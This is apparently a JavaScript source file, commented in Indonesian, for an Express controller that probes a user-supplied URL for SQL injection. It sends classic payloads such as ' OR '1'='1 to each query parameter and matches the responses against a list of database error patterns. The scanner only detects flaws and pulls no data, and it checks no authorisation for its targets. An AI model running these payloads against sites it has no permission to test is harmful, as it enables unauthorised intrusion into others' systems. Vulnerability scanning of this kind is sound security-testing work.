const axios = require('axios');

// ========================================
// PAYLOAD SQL INJECTION BASIC
// ========================================
const PAYLOADS = [
    "'",
    "' OR '1'='1",
    "' OR 1=1 --",
    "1' AND 1=1--",
    "1' AND 1=2--"
];
// ========================================
// DETEKSI ERROR SQL
// ========================================
const SQL_ERRORS = [
    "sql syntax",
    "mysql_fetch",
    "ORA-[0-9]{5}",
    "PostgreSQL",
    "SQLite",
    "Microsoft.*ODBC",
    "Microsoft.*OLE DB",
    "Incorrect syntax near",
    "Unclosed quotation mark",
    "You have an error in your SQL syntax",
    "Division by zero",
    "Unknown column",
    "Warning: mysql",
    "PDOException",
    "mysqli_sql_exception"
];

// ========================================
// EKSTRAK PARAMETER DARI URL
// ========================================
function extractParams(url) {
    const params = {};
    const urlObj = new URL(url);
    for (const [key, value] of urlObj.searchParams) {
        params[key] = value;
    }
    return { baseUrl: urlObj.origin + urlObj.pathname, params };
}

// ========================================
// SCAN SQL INJECTION
// ========================================
async function scanSQLInjection(url) {
    const { baseUrl, params } = extractParams(url);
    
    if (Object.keys(params).length === 0) {
        return { 
            vulnerable: false, 
            message: "⚠️ Tidak ada parameter URL yang bisa diuji. Contoh: /sqlscan https://target.com/page?id=1" 
        };
    }
    
    const results = [];
    
    for (const [param, originalValue] of Object.entries(params)) {
        for (const payload of PAYLOADS) {
            const testUrl = `${baseUrl}?${param}=${encodeURIComponent(payload)}`;
            try {
                const response = await axios.get(testUrl, {
                    timeout: 10000,
                    headers: { 'User-Agent': 'Mozilla/5.0' }
                });
                
                const content = response.data;
                const hasError = SQL_ERRORS.some(error => 
                    new RegExp(error, 'i').test(content)
                );
                
                if (hasError) {
                    results.push({
                        parameter: param,
                        payload: payload,
                        status: response.status,
                        vulnerable: true,
                        errorSnippet: extractErrorSnippet(content)
                    });
                    break; // Stop testing payload lain kalo udah ketemu
                }
            } catch (e) {
                // Timeout atau error koneksi, skip
            }
        }
    }
    
    return {
        url: url,
        testedParams: Object.keys(params),
        vulnerableParams: results.filter(r => r.vulnerable),
        allVulnerable: results.length > 0,
        timestamp: new Date().toISOString()
    };
}

// ========================================
// EKSTRAK SNIPPET ERROR
// ========================================
function extractErrorSnippet(content) {
    for (const error of SQL_ERRORS) {
        const regex = new RegExp(`(.{0,100}${error}.{0,100})`, 'i');
        const match = content.match(regex);
        if (match) {
            return match[0].substring(0, 200);
        }
    }
    return "Error detected but snippet not captured";
}

// ========================================
// MAIN CONTROLLER
// ========================================
async function sqlscanController(req, res) {
    const { url } = req.body;
    
    if (!url) {
        return res.status(400).json({ error: 'URL diperlukan, Bos!' });
    }
    
    try {
        const result = await scanSQLInjection(url);
        res.json(result);
    } catch (e) {
        res.status(500).json({ error: e.message });
    }
}

module.exports = { sqlscanController };
